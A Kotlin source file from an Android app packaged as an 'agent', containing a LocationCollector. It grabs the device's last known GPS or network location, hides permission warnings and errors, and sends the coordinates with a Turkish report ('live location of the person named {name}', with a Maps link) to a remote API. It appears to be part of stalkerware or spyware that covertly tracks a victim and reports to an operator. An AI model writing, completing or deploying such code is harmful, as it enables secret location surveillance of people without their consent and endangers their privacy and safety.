package com.swexy.agent

import android.annotation.SuppressLint
import android.content.Context
import android.location.LocationManager
import org.json.JSONObject

object LocationCollector {

    @SuppressLint("MissingPermission")
    fun collect(ctx: Context) {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc == null) {
                ApiClient.send(ctx, JSONObject().apply {
                    put("event", "location")
                    put("report", "📍 <b>{name}</b> adlı kişinin konumu alınamadı (izin yok veya GPS kapalı).")
                })
                return
            }
            val lat = loc.latitude
            val lon = loc.longitude
            ApiClient.send(ctx, JSONObject().apply {
                put("event", "location")
                put("lat", lat)
                put("lon", lon)
                put("accuracy", loc.accuracy)
                put("ts", System.currentTimeMillis())
                put("report", "📍 <b>{name}</b> adlı kişinin canlı konumu:\nhttps://maps.google.com/?q=$lat,$lon\nDoğruluk: ${loc.accuracy.toInt()}m")
            })
        } catch (_: Exception) {}
    }
}